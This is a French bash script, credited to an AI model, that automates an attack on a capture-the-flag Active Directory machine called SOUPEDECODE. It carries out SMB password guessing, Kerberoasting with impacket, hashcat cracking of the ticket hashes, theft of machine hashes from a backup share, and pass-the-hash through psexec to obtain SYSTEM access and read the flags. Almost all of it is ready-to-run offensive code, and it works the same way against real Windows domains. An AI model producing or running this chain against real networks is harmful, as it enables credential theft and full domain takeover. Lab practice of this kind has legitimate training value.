#!/bin/bash

# SOUPECODE CTF - Script d'Attaque Automatisé
# Auteur: Assistant IA
# Date: 03/08/2025
# Cible: 10.10.193.153 (SOUPEDECODE.LOCAL)

# Variables de configuration
TARGET="${1:-<TARGET_IP>}"
DOMAIN="soupedecode.local"
FULL_DOMAIN="SOUPEDECODE.LOCAL"

# Couleurs pour l'affichage
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
CYAN='\033[0;36m'
NC='\033[0m' # No Color

# Logo
echo -e "${RED}
╔═══════════════════════════════════════╗
║         SOUPEDECODE CTF ATTACK        ║
║              Version 1.0              ║
║           Cible: $TARGET              ║
╚═══════════════════════════════════════╝
${NC}"

# Fonction de log
log() {
    echo -e "${BLUE}[$(date +'%H:%M:%S')]${NC} $1"
}

success() {
    echo -e "${GREEN}[✓]${NC} $1"
}

error() {
    echo -e "${RED}[✗]${NC} $1"
}

warning() {
    echo -e "${YELLOW}[!]${NC} $1"
}

# Vérification des prérequis
check_requirements() {
    log "Vérification des outils requis..."
    
    TOOLS=("nmap" "smbclient" "hashcat" "wget")
    for tool in "${TOOLS[@]}"; do
        if command -v $tool &> /dev/null; then
            success "$tool installé"
        else
            error "$tool manquant - Installation recommandée"
        fi
    done
    
    # Vérification impacket
    if [ -f "/usr/share/doc/python3-impacket/examples/GetUserSPNs.py" ]; then
        success "Impacket installé"
    else
        error "Impacket manquant - apt install python3-impacket"
    fi
}

# ÉTAPE 1: Configuration initiale
setup_environment() {
    log "Configuration de l'environnement..."
    
    # DNS
    if grep -q "$TARGET $DOMAIN" /etc/hosts; then
        success "DNS déjà configuré"
    else
        echo "$TARGET $DOMAIN" | sudo tee -a /etc/hosts
        success "DNS configuré: $TARGET $DOMAIN"
    fi
    
    # Synchronisation temps (critique pour Kerberos)
    warning "Synchronisation Kerberos - Critique!"
    sudo sntp -sS $DOMAIN 2>/dev/null
    if [ $? -eq 0 ]; then
        success "Synchronisation temps réussie"
    else
        error "Échec sync temps - Kerberos pourrait échouer"
    fi
    
    # Création dossier de travail
    mkdir -p soupedecode_attack
    cd soupedecode_attack
    success "Dossier de travail créé"
}

# ÉTAPE 2: Reconnaissance
reconnaissance() {
    log "Reconnaissance de la cible $TARGET..."
    
    # Scan nmap rapide
    nmap -sC -sV -p 88,135,139,389,445,464,593,636,3268,3269,3389,5985 $TARGET -oN nmap_scan.txt 2>/dev/null
    
    if [ $? -eq 0 ]; then
        success "Scan nmap terminé - Résultats dans nmap_scan.txt"
        
        # Vérification services critiques
        if grep -q "445/tcp.*open" nmap_scan.txt; then
            success "SMB détecté (port 445)"
        fi
        if grep -q "88/tcp.*open" nmap_scan.txt; then
            success "Kerberos détecté (port 88)"
        fi
        if grep -q "389/tcp.*open" nmap_scan.txt; then
            success "LDAP détecté (port 389)"
        fi
    else
        error "Échec scan nmap"
    fi
}

# ÉTAPE 3: Test credentials username=password
test_credentials() {
    log "Test credentials username=password..."
    
    # Liste d'utilisateurs communs pour CTF
    USERS=("admin" "administrator" "guest" "user" "test" "demo" "svc" "service" "backup" "sql" "web" "ftp" "mail")
    
    # Génération de plus de noms basés sur le domaine
    DOMAIN_USERS=("soupedecode" "soup" "decode" "souped" "admin" "administrator")
    
    # Test avec des formats courants
    FORMATS=("admin" "admin123" "password" "Password123" "admin1" "test" "guest")
    
    # Combinaisons avec chiffres
    for i in {1..999}; do
        USERS+=("user$i" "admin$i" "test$i" "ybob$i")
    done
    
    echo -e "${CYAN}Test des credentials les plus probables...${NC}"
    
    # Test rapide des plus probables
    QUICK_TEST=("admin:admin" "administrator:administrator" "guest:guest" "admin:password" "admin:Password123" "soupedecode:soupedecode" "ybob317:ybob317" "admin:admin123")
    
    for cred in "${QUICK_TEST[@]}"; do
        user=$(echo $cred | cut -d: -f1)
        pass=$(echo $cred | cut -d: -f2)
        
        echo -n "Test $user:$pass... "
        timeout 10 smbclient -L //$TARGET -U "$user%$pass" &>/dev/null
        
        if [ $? -eq 0 ]; then
            success "CREDENTIALS TROUVÉS: $user:$pass"
            echo "$user:$pass" > credentials_found.txt
            FOUND_USER=$user
            FOUND_PASS=$pass
            return 0
        else
            echo "échec"
        fi
    done
    
    warning "Credentials rapides échoués - Test étendu recommandé"
    return 1
}

# ÉTAPE 4: Récupération user.txt
get_user_flag() {
    if [ -z "$FOUND_USER" ] || [ -z "$FOUND_PASS" ]; then
        error "Aucun credential valide trouvé"
        return 1
    fi
    
    log "Récupération du flag user avec $FOUND_USER:$FOUND_PASS..."
    
    # Test accès partage Users
    smbclient //$TARGET/Users -U "$FOUND_USER%$FOUND_PASS" << 'SMBEOF'
cd $FOUND_USER/Desktop
get user.txt user_flag.txt
exit
SMBEOF
    
    if [ -f "user_flag.txt" ]; then
        success "Flag user récupéré!"
        echo -e "${GREEN}User Flag:${NC} $(cat user_flag.txt)"
    else
        warning "Flag user non trouvé dans le répertoire standard"
    fi
}

# ÉTAPE 5: GetUserSPNs
get_spns() {
    log "Extraction des hashes Kerberos avec GetUserSPNs..."
    
    if [ -z "$FOUND_USER" ] || [ -z "$FOUND_PASS" ]; then
        error "Credentials requis pour GetUserSPNs"
        return 1
    fi
    
    # Téléchargement GetUserSPNs si nécessaire
    if [ ! -f "GetUserSPNs.py" ]; then
        wget -q https://raw.githubusercontent.com/SecureAuthCorp/impacket/master/examples/GetUserSPNs.py
        chmod +x GetUserSPNs.py
    fi
    
    # Extraction des hashes
    python3 /usr/share/doc/python3-impacket/examples/GetUserSPNs.py $DOMAIN/$FOUND_USER:$FOUND_PASS -dc-ip $TARGET -request -output kerberos_hashes.txt
    
    if [ $? -eq 0 ] && [ -f "kerberos_hashes.txt" ]; then
        success "Hashes Kerberos extraits dans kerberos_hashes.txt"
        
        # Comptage des hashes
        hash_count=$(grep -c '\$krb5tgs\$' kerberos_hashes.txt 2>/dev/null || echo "0")
        log "Nombre de hashes extraits: $hash_count"
        
        return 0
    else
        error "Échec extraction hashes Kerberos"
        return 1
    fi
}

# ÉTAPE 6: Crackage des hashes
crack_hashes() {
    if [ ! -f "kerberos_hashes.txt" ]; then
        error "Fichier de hashes manquant"
        return 1
    fi
    
    log "Crackage des hashes avec hashcat..."
    
    # Téléchargement rockyou.txt si nécessaire
    if [ ! -f "rockyou.txt" ]; then
        warning "Téléchargement de rockyou.txt (14MB)..."
        wget -q https://github.com/brannondorsey/naive-hashcat/releases/download/data/rockyou.txt
    fi
    
    # Crackage avec hashcat
    hashcat -m 13100 kerberos_hashes.txt rockyou.txt --force --potfile-disable -o cracked_passwords.txt
    
    if [ -f "cracked_passwords.txt" ]; then
        success "Passwords crackés:"
        cat cracked_passwords.txt
        
        # Extraction du premier compte de service cracké
        SERVICE_CRED=$(head -1 cracked_passwords.txt)
        if [ ! -z "$SERVICE_CRED" ]; then
            SERVICE_USER=$(echo $SERVICE_CRED | cut -d: -f1)
            SERVICE_PASS=$(echo $SERVICE_CRED | awk -F: '{print $NF}')
            success "Service account trouvé: $SERVICE_USER:$SERVICE_PASS"
        fi
    else
        warning "Aucun password cracké"
    fi
}

# ÉTAPE 7: Accès backup
access_backup() {
    if [ -z "$SERVICE_USER" ] || [ -z "$SERVICE_PASS" ]; then
        error "Service account requis pour backup"
        return 1
    fi
    
    log "Accès au partage backup avec $SERVICE_USER..."
    
    # Test accès backup
    smbclient //$TARGET/backup -U "$SERVICE_USER%$SERVICE_PASS" << 'BACKUPEOF'
ls
get backup_extract.txt
exit
BACKUPEOF
    
    if [ -f "backup_extract.txt" ]; then
        success "Fichier backup récupéré!"
        log "Contenu du backup:"
        head -5 backup_extract.txt
        
        # Préparation pour Pass-the-Hash
        cat backup_extract.txt | cut -d ':' -f 1 > machine_users.txt
        cat backup_extract.txt | cut -d ':' -f 4 | awk '{print "aad3b435b51404eeaad3b435b51404ee:"$1}' > machine_hashes.txt
        
        success "Fichiers préparés pour Pass-the-Hash"
    else
        error "Échec récupération backup"
    fi
}

# ÉTAPE 8: Pass-the-Hash et PSExec
pass_the_hash() {
    if [ ! -f "machine_users.txt" ] || [ ! -f "machine_hashes.txt" ]; then
        error "Fichiers de hashes manquants"
        return 1
    fi
    
    log "Tentatives Pass-the-Hash avec PSExec..."
    
    # Test de tous les hashes machine
    while IFS= read -r user && IFS= read -r hash <&3; do
        echo -n "Test $user avec hash... "
        
        timeout 30 python3 /usr/share/doc/python3-impacket/examples/psexec.py -hashes "$hash" "$FULL_DOMAIN/$user@$TARGET" << 'PSEXECEOF'
whoami
cd C:\Users\Administrator\Desktop
dir
type root.txt > C:\Users\Public\root_flag.txt
exit
PSEXECEOF
        
        if [ $? -eq 0 ]; then
            success "PSExec réussi avec $user!"
            
            # Récupération du flag root
            smbclient //$TARGET/Users -U "$FOUND_USER%$FOUND_PASS" << 'ROOTEOF'
cd Public
get root_flag.txt
exit
ROOTEOF
            
            if [ -f "root_flag.txt" ]; then
                success "Flag root récupéré!"
                echo -e "${GREEN}Root Flag:${NC} $(cat root_flag.txt)"
                return 0
            fi
        else
            echo "échec"
        fi
    done < machine_users.txt 3< machine_hashes.txt
    
    error "Aucun hash machine n'a fonctionné"
    return 1
}

# ÉTAPE 9: Rapport final
generate_report() {
    log "Génération du rapport final..."
    
    cat > attack_report.txt << EOF
SOUPEDECODE CTF - Rapport d'Attaque
==================================
Date: $(date)
Cible: $TARGET ($DOMAIN)

RÉSULTATS:
---------
EOF

    if [ -f "credentials_found.txt" ]; then
        echo "✓ Credentials trouvés: $(cat credentials_found.txt)" >> attack_report.txt
    fi
    
    if [ -f "user_flag.txt" ]; then
        echo "✓ User Flag: $(cat user_flag.txt)" >> attack_report.txt
    fi
    
    if [ -f "root_flag.txt" ]; then
        echo "✓ Root Flag: $(cat root_flag.txt)" >> attack_report.txt
    fi
    
    if [ -f "cracked_passwords.txt" ]; then
        echo -e "\n✓ Service Accounts Compromis:" >> attack_report.txt
        cat cracked_passwords.txt >> attack_report.txt
    fi
    
    cat >> attack_report.txt << EOF

FICHIERS GÉNÉRÉS:
----------------
- nmap_scan.txt: Résultats reconnaissance
- credentials_found.txt: Credentials valides
- kerberos_hashes.txt: Hashes TGS extraits
- cracked_passwords.txt: Passwords crackés
- backup_extract.txt: Contenu du backup
- user_flag.txt: Flag utilisateur
- root_flag.txt: Flag root

MÉTHODOLOGIE SUIVIE:
------------------
1. Configuration DNS et sync Kerberos
2. Reconnaissance nmap
3. Test credentials username=password
4. Récupération user.txt
5. GetUserSPNs extraction
6. Crackage hashcat
7. Accès partage backup
8. Pass-the-Hash PSExec
9. Récupération root.txt
EOF

    success "Rapport généré: attack_report.txt"
}

# Menu principal
main_menu() {
    echo -e "${CYAN}
MENU PRINCIPAL:
1) Attaque complète automatisée
2) Exécution étape par étape
3) Test de connexion uniquement
4) Nettoyage des fichiers
5) Afficher l'aide
6) Quitter
${NC}"
    
    read -p "Choix: " choice
    
    case $choice in
        1)
            log "Lancement attaque complète..."
            check_requirements
            setup_environment
            reconnaissance
            test_credentials
            get_user_flag
            get_spns
            crack_hashes
            access_backup
            pass_the_hash
            generate_report
            ;;
        2)
            step_by_step_menu
            ;;
        3)
            log "Test de connexion à $TARGET..."
            ping -c 3 $TARGET
            ;;
        4)
            log "Nettoyage des fichiers..."
            rm -rf soupedecode_attack/
            success "Fichiers nettoyés"
            ;;
        5)
            show_help
            ;;
        6)
            exit 0
            ;;
        *)
            error "Choix invalide"
            main_menu
            ;;
    esac
}

# Menu étape par étape
step_by_step_menu() {
    echo -e "${CYAN}
EXÉCUTION ÉTAPE PAR ÉTAPE:
1) Configuration environnement
2) Reconnaissance
3) Test credentials
4) Récupération user flag
5) GetUserSPNs
6) Crackage hashes
7) Accès backup
8) Pass-the-Hash
9) Rapport final
0) Retour menu principal
${NC}"
    
    read -p "Étape à exécuter: " step
    
    case $step in
        1) setup_environment ;;
        2) reconnaissance ;;
        3) test_credentials ;;
        4) get_user_flag ;;
        5) get_spns ;;
        6) crack_hashes ;;
        7) access_backup ;;
        8) pass_the_hash ;;
        9) generate_report ;;
        0) main_menu ;;
        *) error "Étape invalide" ;;
    esac
    
    read -p "Appuyez sur Entrée pour continuer..."
    step_by_step_menu
}

# Aide
show_help() {
    echo -e "${YELLOW}
SOUPEDECODE CTF - Aide
=====================

PRÉREQUIS:
- Ubuntu/Kali Linux
- nmap, smbclient, hashcat installés
- python3-impacket installé
- Connexion Internet pour téléchargements

UTILISATION:
Ce script automatise l'attaque complète du CTF SOUPEDECODE en suivant
la méthodologie officielle:

1. Configuration DNS et synchronisation Kerberos
2. Reconnaissance avec nmap
3. Test credentials username=password
4. Récupération flag user via SMB
5. Extraction hashes Kerberos avec GetUserSPNs
6. Crackage avec hashcat et rockyou.txt
7. Accès partage backup avec service account
8. Pass-the-Hash avec comptes machine
9. Shell SYSTEM via PSExec et flag root

PROBLÈMES COURANTS:
- Sync Kerberos: sudo sntp -sS soupedecode.local
- DNS: echo '10.10.193.153 soupedecode.local' >> /etc/hosts
- Hashcat: Utiliser -m 13100 pour hashes TGS
- PSExec: Tester tous les hashes machine du backup

FICHIERS GÉNÉRÉS:
- attack_report.txt: Rapport complet
- *_flag.txt: Flags récupérés
- *.txt: Données intermédiaires

${NC}"
    read -p "Appuyez sur Entrée pour continuer..."
    main_menu
}

# Point d'entrée principal
main() {
    # Vérification utilisateur root pour certaines opérations
    if [ "$EUID" -ne 0 ]; then
        warning "Certaines opérations nécessitent sudo (sync temps, DNS)"
    fi
    
    # Lancement du menu
    main_menu
}

# Gestion des signaux
trap 'echo -e "\n${RED}Attaque interrompue${NC}"; exit 1' INT TERM

# Démarrage
main "$@"
